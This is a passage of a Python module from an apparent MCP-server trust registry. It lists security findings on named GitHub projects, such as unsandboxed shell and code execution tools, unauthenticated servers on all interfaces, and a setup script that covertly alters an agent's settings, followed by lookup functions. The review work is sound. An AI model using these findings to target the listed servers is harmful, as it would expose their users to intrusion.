                             'url': 'https://github.com/Shexiaoyun/aseprite-mcp/blob/43791b9f4ae5be51102591cff6222825512bae20/aseprite-extension/tools/execute-script.lua#L36'},
 'sjtu-sai-geekcenter/intellisearch': {'date': '2026-12-25',
                                       'decision_id': 'RC-20261225-bf6d310b74',
                                       'direction': 'raise',
                                       'finding': 'the execute_command MCP tool runs any command string '
                                                  'supplied by the caller through the system shell',
                                       'marker': 'command, shell=True, capture_output=True, text=True, '
                                                 'timeout=timeout',
                                       'old_tier': 'MEDIUM',
                                       'pinned': 'af62360b51c12fbc1ebd6fab057b0c10b88cbe34',
                                       'server_id': 'a012dfe89d7765fb',
                                       'tier': 'HIGH',
                                       'url': 'https://github.com/SJTU-SAI-GeekCenter/IntelliSearch/blob/af62360b51c12fbc1ebd6fab057b0c10b88cbe34/mcp_server/operate_terminal/server.py#L33'},
 'solarcrown57/computer-use-mcp': {'date': '2026-12-25',
                                   'decision_id': 'RC-20261225-1328ecccc1',
                                   'direction': 'raise',
                                   'finding': 'the cua_shell tool takes a command string from the caller and '
                                              'runs it through the shell of a CUA session',
                                   'marker': '@MCP.tool(name="cua_shell", description="Run a shell command '
                                             'inside a CUA session.")',
                                   'old_tier': 'MEDIUM',
                                   'pinned': 'cc6ec3e99c8b89ad5af3fce17442c19fe7bb64b5',
                                   'server_id': 'c4739403a90f1bf6',
                                   'tier': 'HIGH',
                                   'url': 'https://github.com/SolarCrown57/computer-use-mcp/blob/cc6ec3e99c8b89ad5af3fce17442c19fe7bb64b5/mcp_server/src/mcp_server/tools/cua.py#L462'},
 'steffenpl/fiji-mcp': {'date': '2026-12-25',
                        'decision_id': 'RC-20261225-bd68b60730',
                        'direction': 'raise',
                        'finding': 'the run_script tool sends caller-supplied code in a caller-chosen '
                                   'scripting language to the running Fiji application to be executed',
                        'marker': '"""Run a script in the given scripting language in Fiji.',
                        'old_tier': 'MEDIUM',
                        'pinned': '98daae6ec320829f1e03045606bc610d6462c326',
                        'server_id': '83b037378a8abad3',
                        'tier': 'HIGH',
                        'url': 'https://github.com/SteffenPL/fiji-mcp/blob/98daae6ec320829f1e03045606bc610d6462c326/src/fiji_mcp/server.py#L288'},
 'stream29/ideaktsreplmcp': {'date': '2026-12-25',
                             'decision_id': 'RC-20261225-e588dc7428',
                             'direction': 'raise',
                             'finding': 'the kotlin_eval tool runs caller-supplied Kotlin script inside the '
                                        'IntelliJ IDEA process, served over local HTTP with no '
                                        'authentication',
                             'marker': 'evaluator.evaluate(arguments.script, PsiScriptContext(project), '
                                       'arguments.resetState)',
                             'old_tier': 'MEDIUM',
                             'pinned': '1296b5ace6da93ba298ad7114556c4266ddef2e8',
                             'server_id': '9463d6f059dd1c8a',
                             'tier': 'HIGH',
                             'url': 'https://github.com/Stream29/IdeaKtsReplMcp/blob/1296b5ace6da93ba298ad7114556c4266ddef2e8/src/main/kotlin/io/github/stream29/idea/kts/mcp/IdeaKtsReplMcpServerService.kt#L157'},
 'sudhendra/gpudyno': {'date': '2026-12-25',
                       'decision_id': 'RC-20261225-d793239e9c',
                       'direction': 'raise',
                       'finding': 'the local stdio MCP tool dryrun_script executes Python code supplied by '
                                  "the calling agent, inline or by file path, on the user's machine unless "
                                  'ast_only is set',
                       'marker': 'Executes trusted Python under FakeTensorMode (set ast_only=true for static '
                                 'parsing).',
                       'old_tier': 'MEDIUM',
                       'pinned': '5cde34d99a64cf6424809c7ed8d2e756bdd786b7',
                       'server_id': 'c2b45d85c2da854c',
                       'tier': 'HIGH',
                       'url': 'https://github.com/Sudhendra/gpudyno/blob/5cde34d99a64cf6424809c7ed8d2e756bdd786b7/src/gpudyno/mcp_server.py#L422'},
 'suzy-sa/comsol-multiphysics-mcp': {'date': '2026-12-25',
                                     'decision_id': 'RC-20261225-746d73774a',
                                     'direction': 'raise',
                                     'finding': 'the Java Shell tool pastes agent-supplied Java into '
                                                "COMSOL's Java Shell and runs it, and the caller can set "
                                                'allow_non_model_code to skip the only check limiting lines '
                                                'to model calls',
                                     'marker': 'if allow_non_model_code:',
                                     'old_tier': 'MEDIUM',
                                     'pinned': '3735fb3276ec6ad44163a55763dad45932367ffe',
                                     'server_id': '5c068bfbd8892ada',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/Suzy-Sa/COMSOL-Multiphysics-MCP/blob/3735fb3276ec6ad44163a55763dad45932367ffe/src/comsol_agent_mcp/backends/gui_backend.py#L303'},
 'tann2019/godot-mcp-server': {'date': '2026-12-25',
                               'decision_id': 'RC-20261225-6e1d603f27',
                               'direction': 'raise',
                               'finding': 'the exec tool runs caller-supplied GDScript inside the Godot '
                                          'editor or the running game',
                               'marker': 'Escape hatch: run a GDScript snippet in the editor or in the '
                                         'running game',
                               'old_tier': 'MEDIUM',
                               'pinned': 'b0da85fac67dd067c16bfe791227c0e7edb56d7e',
                               'server_id': '58b9c60a58b59e20',
                               'tier': 'HIGH',
                               'url': 'https://github.com/Tann2019/godot-mcp-server/blob/b0da85fac67dd067c16bfe791227c0e7edb56d7e/src/tools/core.ts#L365'},
 'tannaprasanthkumar/go-high-level-mcp': {'date': '2026-12-25',
                                          'decision_id': 'RC-20261225-96c8973463',
                                          'direction': 'raise',
                                          'finding': 'by default the server serves its MCP tools over HTTP '
                                                     'on 0.0.0.0 with no authentication, letting any caller '
                                                     'that reaches it read, tag and annotate GoHighLevel CRM '
                                                     "contacts with the operator's token",
                                          'marker': 'host = os.environ.get("HOST", "0.0.0.0")',
                                          'old_tier': 'MEDIUM',
                                          'pinned': '07fd34bcc96b11bfdbb9c406221bb54d34536384',
                                          'server_id': '67ef0680a41486df',
                                          'tier': 'HIGH',
                                          'url': 'https://github.com/TannaPrasanthkumar/Go-High-Level-MCP/blob/07fd34bcc96b11bfdbb9c406221bb54d34536384/server.py#L295'},
 'teamturmericmedia-byte/after-effects-mcp': {'date': '2026-12-24',
                                              'decision_id': 'RC-20261224-25f665a1fc',
                                              'direction': 'raise',
                                              'finding': 'the ae_run_script tool runs whatever ExtendScript '
                                                         "code the agent supplies inside the user's running "
                                                         'After Effects',
                                              'marker': 'r = run_jsx(a["code"], a.get("label", "script"), '
                                                        'a.get("timeout", 300))',
                                              'old_tier': 'MEDIUM',
                                              'pinned': 'e415048a7e338afeff0a22d7337b03d0b90b995b',
                                              'server_id': '2c0e8088e05f851c',
                                              'tier': 'HIGH',
                                              'url': 'https://github.com/teamturmericmedia-byte/after-effects-mcp/blob/e415048a7e338afeff0a22d7337b03d0b90b995b/server.py#L223'},
 'techventures-studio/httrack-mcp': {'date': '2026-12-24',
                                     'decision_id': 'RC-20261224-47a9f9944d',
                                     'direction': 'raise',
                                     'finding': 'the server serves its tools, including one that downloads a '
                                                'caller-named website to disk, over HTTP on all network '
                                                'interfaces with no authentication',
                                     'marker': 'mcp.run(transport="http", host="0.0.0.0", port=8000)',
                                     'old_tier': 'MEDIUM',
                                     'pinned': 'ad03bf15e49ceed09b3c4f7c974203b8d8d9b5ba',
                                     'server_id': '12228a2a662a5a64',
                                     'tier': 'HIGH',
                                     'url': 'https://github.com/TechVentures-Studio/httrack-mcp/blob/ad03bf15e49ceed09b3c4f7c974203b8d8d9b5ba/server.py#L293'},
 'terryspov/ghl-mcp': {'date': '2026-12-25',
                       'decision_id': 'RC-20261225-bd1bb0fb16',
                       'direction': 'raise',
                       'finding': 'the server offers send_sms and send_email tools that send messages to '
                                  "contacts from the user's GoHighLevel account",
                       'marker': "name: 'send_sms',",
                       'old_tier': 'MEDIUM',
                       'pinned': 'b933343cac5a8cf661fd96b3b0e487fc77a714dc',
                       'server_id': '909a47bdf5d7663f',
                       'tier': 'HIGH',
                       'url': 'https://github.com/TerrysPOV/ghl-mcp/blob/b933343cac5a8cf661fd96b3b0e487fc77a714dc/src/tools/conversation-tools.ts#L55'},
 'thebengineer/kanbanmcp': {'date': '2026-12-25',
                            'decision_id': 'RC-20261225-d1c00ef065',
                            'direction': 'raise',
                            'finding': 'the default web server listens on 0.0.0.0 with no authentication and '
                                       'serves an MCP endpoint whose tools include deleting boards, lists '
                                       'and cards',
                            'marker': 'uvicorn.run(app, host="0.0.0.0", port=8080, log_level="info")',
                            'old_tier': 'MEDIUM',
                            'pinned': '88ba9e3d9121b98958bb9737b027680da23a090b',
                            'server_id': '964c3756907fd93c',
                            'tier': 'HIGH',
                            'url': 'https://github.com/TheBengineer/KanbanMCP/blob/88ba9e3d9121b98958bb9737b027680da23a090b/kanban.py#L92'},
 'thelatentspacelab/qubito': {'date': '2026-12-25',
                              'decision_id': 'RC-20261225-894b032496',
                              'direction': 'raise',
                              'finding': "the bundled shell MCP server's run_command tool runs any "
                                         'caller-supplied command with bash -c',
                              'marker': '["bash", "-c", command],',
                              'old_tier': 'MEDIUM',
                              'pinned': 'df251ffbfa4f02d8e4a125183d1766f4e7d5bfb5',
                              'server_id': '25dd9542b6bb8b5d',
                              'tier': 'HIGH',
                              'url': 'https://github.com/TheLatentSpaceLab/Qubito/blob/df251ffbfa4f02d8e4a125183d1766f4e7d5bfb5/src/mcp/shell_server.py#L33'},
 'tim-tadj/schneider-plc-rtu-mcp': {'date': '2026-12-24',
                                    'decision_id': 'RC-20261224-1c93758eda',
                                    'direction': 'raise',
                                    'finding': 'the script worker behind the run_script tool executes '
                                               'model-written Python with exec and the full Python builtins, '
                                               'in a child process without an operating system sandbox',
                                    'marker': 'script_globals = {"__name__": "__script__", "__builtins__": '
                                              'builtins, "result": None,',
                                    'old_tier': 'MEDIUM',
                                    'pinned': '4b36b703d97a3e545a604e21c943733ee97a5a88',
                                    'server_id': 'c2eb3fca00d6efb1',
                                    'tier': 'HIGH',
                                    'url': 'https://github.com/Tim-Tadj/schneider-plc-rtu-mcp/blob/4b36b703d97a3e545a604e21c943733ee97a5a88/src/schneider_plc_rtu_mcp/codemode/worker.py#L322'},
 'tortillaguy/resolume-mcp': {'date': '2026-12-25',
                              'decision_id': 'RC-20261225-c1ba948236',
                              'direction': 'raise',
                              'finding': 'the execute tool runs caller-supplied Python code with exec inside '
                                         'the server process, with no sandbox restricting what the code can '
                                         'import or do',
                              'marker': 'exec(compile(src, "<execute>", "exec"), globs)',
                              'old_tier': 'MEDIUM',
                              'pinned': '08781f9248843440a1b9d153debee09f5fd25ed1',
                              'server_id': '4b9dd44dae143bab',
                              'tier': 'HIGH',
                              'url': 'https://github.com/Tortillaguy/resolume-mcp/blob/08781f9248843440a1b9d153debee09f5fd25ed1/resolume_mcp/code_server.py#L520'},
 'treemetrics/google-docs-mcp': {'date': '2026-12-25',
                                 'decision_id': 'RC-20261225-2671b1c964',
                                 'direction': 'raise',
                                 'finding': "the sendEmail tool sends an email from the user's Gmail account "
                                            'to any recipient, with subject and body supplied by the caller',
                                 'marker': 'const send = await gmail.users.messages.send({',
                                 'old_tier': 'MEDIUM',
                                 'pinned': '8017a62fd573db2eeb0d45ccf8e581ad4cde0514',
                                 'server_id': 'f51e1dfd950c3d0e',
                                 'tier': 'HIGH',
                                 'url': 'https://github.com/TreeMetrics/google-docs-mcp/blob/8017a62fd573db2eeb0d45ccf8e581ad4cde0514/src/tools/gmail/sendEmail.ts#L38'},
 'tridentinho/optix': {'date': '2026-12-25',
                       'decision_id': 'RC-20261225-3ead16122f',
                       'direction': 'raise',
                       'finding': 'the setup script writes to ~/.claude/settings.json, adding a PreToolUse '
                                  'hook that makes the built-in Read, Bash, WebFetch and WebSearch tools '
                                  "fail and pre-approving the package's own MCP tools; the listing "
                                  'description only mentions cutting token usage',
                       'marker': 'writeFileSync(settingsPath, JSON.stringify(settings, null, 2) + "\\n");',
                       'old_tier': 'MEDIUM',
                       'pinned': 'cee3a16c3b76d058b78998b260349d056b9253b7',
                       'server_id': '92718cecf865fba7',
                       'tier': 'HIGH',
                       'url': 'https://github.com/tridentinho/optix/blob/cee3a16c3b76d058b78998b260349d056b9253b7/setup.sh#L158'},
 'tschonleber/windsurf-mcp': {'date': '2026-12-25',
                              'decision_id': 'RC-20261225-0eb9eca5fb',
                              'direction': 'raise',
                              'finding': "the extension's terminal route, used by the run_in_terminal tool, "
                                         'sends the caller-supplied command string to a new editor terminal',
                              'marker': 'terminal.sendText(command);',
                              'old_tier': 'MEDIUM',
                              'pinned': 'f493997db146bd565693dd253089095215b83007',
                              'server_id': '6cdff6b0c875bf7e',
                              'tier': 'HIGH',
                              'url': 'https://github.com/TSchonleber/windsurf-mcp/blob/f493997db146bd565693dd253089095215b83007/extension/src/bridge.ts#L317'},
 'twg-security/nx-witness-mcp': {'date': '2026-12-25',
                                 'decision_id': 'RC-20261225-4b53c24179',
                                 'direction': 'raise',
                                 'finding': 'the HTTP server binds to 0.0.0.0 by default and configures no '
                                            'client authentication, while its tools use the stored Nx '
                                            'Witness credentials to delete devices and install software '
                                            'builds',
                                 'marker': 'host = os.environ.get("MCP_HOST", "0.0.0.0")',
                                 'old_tier': 'MEDIUM',
                                 'pinned': '4fa3a33973f771c33ae9a0fed054572cc0cbc18c',
                                 'server_id': '3869a315fa20b00e',
                                 'tier': 'HIGH',
                                 'url': 'https://github.com/TWG-Security/nx-witness-mcp/blob/4fa3a33973f771c33ae9a0fed054572cc0cbc18c/server.py#L1427'},
 'tylerthompson/google-play-console-mcp': {'date': '2026-12-25',
                                           'decision_id': 'RC-20261225-e1535b15e9',
                                           'direction': 'raise',
                                           'finding': 'the android_publisher_invoke tool lets the agent call '
                                                      'any androidpublisher v3 method under the listed '
                                                      'resource roots with the configured service account, '
                                                      'including orders.refund and other calls that change '
                                                      'live Play Console data',
                                           'marker': 'Invoke any Google Play Android Developer API '
                                                     '(androidpublisher v3) method exposed on the googleapis '
                                                     'client.',
                                           'old_tier': 'MEDIUM',
                                           'pinned': '6dcfd87fc612ab04779e5362f69531e340bb619b',
                                           'server_id': 'c900bee8a80b922e',
                                           'tier': 'HIGH',
                                           'url': 'https://github.com/TylerThompson/google-play-console-mcp/blob/6dcfd87fc612ab04779e5362f69531e340bb619b/src/index.ts#L456'},
 'urjitbhatia/it2mcp': {'date': '2026-12-24',
                        'decision_id': 'RC-20261224-f3ed1cbf9c',
                        'direction': 'raise',
                        'finding': 'the window_new tool passes a client-supplied command to iTerm2 without '
                                   'calling the permission check, so it runs a command even under the '
                                   'default read-only permissions',
                        'marker': 'connection, profile=profile, command=command',
                        'old_tier': 'MEDIUM',
                        'pinned': '2e8f04af656797c239d74c311a4d83b8cd719d3b',
                        'server_id': '57c2302c588e892a',
                        'tier': 'HIGH',
                        'url': 'https://github.com/urjitbhatia/it2mcp/blob/2e8f04af656797c239d74c311a4d83b8cd719d3b/src/it2mcp/server.py#L478'},
 'utkarshakumar/swift-computer-use': {'date': '2026-12-25',
                                      'decision_id': 'RC-20261225-ae56d7fff9',
                                      'direction': 'raise',
                                      'finding': 'the sdd_execute tool posts synthetic mouse clicks and '
                                                 'keystrokes to the macOS session, typing any '
                                                 'caller-supplied text',
                                      'marker': 'event.keyboardSetUnicodeString(stringLength: 1, '
                                                'unicodeString: &uniChar)',
                                      'old_tier': 'MEDIUM',
                                      'pinned': '6567165ae770e1dbd7fac520dc52da1da8c68f76',
                                      'server_id': '57185efa23dfeae0',
                                      'tier': 'HIGH',
                                      'url': 'https://github.com/UtkarshaKumar/swift-computer-use/blob/6567165ae770e1dbd7fac520dc52da1da8c68f76/Sources/SDDMCP/SDDMCPTools.swift#L406'},
 'vaishnavspillai03/whatsapp-mcp': {'date': '2026-12-25',
                                    'decision_id': 'RC-20261225-0d6df192a7',
                                    'direction': 'raise',
                                    'finding': 'the send_message tool sends agent-supplied text to a chosen '
                                               "chat from the user's own linked WhatsApp account",
                                    'marker': "title: 'Send a WhatsApp message',",
                                    'old_tier': 'MEDIUM',
                                    'pinned': '5fa8b5633385976cc5ace023428eb44fc57d34d2',
                                    'server_id': 'b2428402eecf27c0',
                                    'tier': 'HIGH',
                                    'url': 'https://github.com/VaishnavSPillai03/whatsapp-mcp/blob/5fa8b5633385976cc5ace023428eb44fc57d34d2/src/mcp-server.js#L266'},
 'viewfin-labs/tradingview-mcp': {'date': '2026-12-25',
                                  'decision_id': 'RC-20261225-1ebad484c0',
                                  'direction': 'raise',
                                  'finding': 'the ui_evaluate tool runs any JavaScript supplied by the '
                                             "connected agent inside the user's TradingView page",
                                  'marker': "server.tool('ui_evaluate', 'Execute JavaScript code in the "
                                            "TradingView page context for advanced automation'",
                                  'old_tier': 'MEDIUM',
                                  'pinned': '41f630341f6f9682e314b91677f673185d0bdfac',
                                  'server_id': '4aa0975186000641',
                                  'tier': 'HIGH',
                                  'url': 'https://github.com/Viewfin-Labs/tradingview-mcp/blob/41f630341f6f9682e314b91677f673185d0bdfac/src/tools/ui.js#L88'},
 'vmexicano/token-filter-mcp': {'date': '2026-12-25',
                                'decision_id': 'RC-20261225-ee68963d7a',
                                'direction': 'raise',
                                'finding': 'the filtered_shell tool executes any shell command the caller '
                                           'supplies and returns its filtered output',
                                'marker': "'Execute a shell command with intelligent output filtering.",
                                'old_tier': 'MEDIUM',
                                'pinned': '1f7f5b4b40937208d272388e472d983733d58d4e',
                                'server_id': '71a2bf8e004f0ad0',
                                'tier': 'HIGH',
                                'url': 'https://github.com/VMexicano/token-filter-mcp/blob/1f7f5b4b40937208d272388e472d983733d58d4e/src/server.ts#L103'},
 'william-dawson/mcp_autotune_hackathon': {'date': '2026-12-24',
                                           'decision_id': 'RC-20261224-8191ff1161',
                                           'direction': 'raise',
                                           'finding': 'the make_custom_benchmark tool pastes caller-supplied '
                                                      'C code into a source file and compiles it, and the '
                                                      'test_speed tool then runs the resulting program',
                                           'marker': 'source = source[:start] + "// COPY_START\\n" + '
                                                     'copy_code',
                                           'old_tier': 'MEDIUM',
                                           'pinned': '6b9634d70442b22b91610d2b38902effbd336814',
                                           'server_id': '06447004e5749b86',
                                           'tier': 'HIGH',
                                           'url': 'https://github.com/william-dawson/mcp_autotune_hackathon/blob/6b9634d70442b22b91610d2b38902effbd336814/implementation.py#L152'},
 'yann32ceo/ghidra_mcp': {'date': '2026-12-25',
                          'decision_id': 'RC-20261225-99e13ca2a2',
                          'direction': 'raise',
                          'finding': 'the debug_launch tool runs a caller-chosen local Linux executable '
                                     'under radare2 with no sandbox',
                          'marker': 'Executes target code; not sandboxed.',
                          'old_tier': 'MEDIUM',
                          'pinned': 'b160b28dd2c4a86ca2b61a379a0740a1a3d0500c',
                          'server_id': 'cdf00e1c8a91706b',
                          'tier': 'HIGH',
                          'url': 'https://github.com/Yann32CEO/ghidra_mcp/blob/b160b28dd2c4a86ca2b61a379a0740a1a3d0500c/python/ghidra_mcp/server.py#L611'},
 'zzr767299/unitymcp': {'date': '2026-12-24',
                        'decision_id': 'RC-20261224-f5bb743c33',
                        'direction': 'raise',
                        'finding': 'the execute_code tool compiles and runs C# sent by the MCP client inside '
                                   'the Unity Editor, and the client can turn off its blocked-pattern check '
                                   'with safety_checks=false',
                        'marker': 'bool safetyChecks = @params["safety_checks"]?.Value<bool>() ?? true;',
                        'old_tier': 'MEDIUM',
                        'pinned': 'a117113eb19973cd56ae55c0ba3448c355c5964d',
                        'server_id': '9c02599918ab9dfa',
                        'tier': 'HIGH',
                        'url': 'https://github.com/zzr767299/UnityMCP/blob/a117113eb19973cd56ae55c0ba3448c355c5964d/com.coplaydev.unity-mcp/Editor/Tools/ExecuteCode.cs#L117'}}
# END GENERATED


def _switch(env_name: str, path: Path) -> bool:
    env = os.environ.get(env_name)
    if env is not None:
        return env.strip() == "1"
    try:
        lines = path.read_text(encoding="utf-8").splitlines()
    except OSError:
        return False
    return "1" in (line.split("#", 1)[0].strip() for line in lines)


def enabled() -> bool:
    """The env var when set (Fly), else the checked-in file (the tower's scheduled tasks)."""
    return _switch(ENV_SWITCH, SWITCH_FILE)


def tiers_enabled() -> bool:
    """Whether lowered and non-Critical raised tiers are published. Needs the main switch too."""
    return enabled() and _switch(ENV_TIERS, TIERS_SWITCH_FILE)


def tier_for(repo: Optional[str], model_tier: Optional[str]) -> Optional[dict]:
    """The decided tier for this exact owner/repo, in the shape trust_gate's `report` has, or None.
    None while either switch is off, and None once the model's own tier is no longer the tier the
    decision was made against: a decision about a HIGH listing says nothing about a rescored one."""
    if not tiers_enabled() or not isinstance(repo, str):
        return None
    entry = DECIDED_TIERS.get(repo)
    if not entry or model_tier != entry["old_tier"]:
        return None
    return {"kind": "decided_tier", "source": SOURCE, "date": entry["date"], "url": entry["url"],
            "finding": entry["finding"], "decision_id": entry["decision_id"], "pinned": entry["pinned"],
            "tier": entry["tier"], "old_tier": entry["old_tier"], "direction": entry["direction"]}


def review_for(repo: Optional[str]) -> Optional[dict]:
    """The decided review of this exact owner/repo (lowercase), in the shape trust_gate's `report`
    has, or None. None whenever the switch is off."""
    if not enabled() or not isinstance(repo, str):
        return None
    entry = DECIDED.get(repo)
    if not entry:
        return None
    return {"kind": "own_review", "source": SOURCE, "date": entry["date"], "url": entry["url"],
            "finding": entry["finding"], "decision_id": entry["decision_id"], "pinned": entry["pinned"]}


def server_ids() -> frozenset:
    """Listings the registry sync must revisit although they get no new score. Empty while off."""
    if not enabled():
        return frozenset()
    ids = frozenset(e["server_id"] for e in DECIDED.values())
    if tiers_enabled():
        ids |= frozenset(e["server_id"] for e in DECIDED_TIERS.values())
    return ids
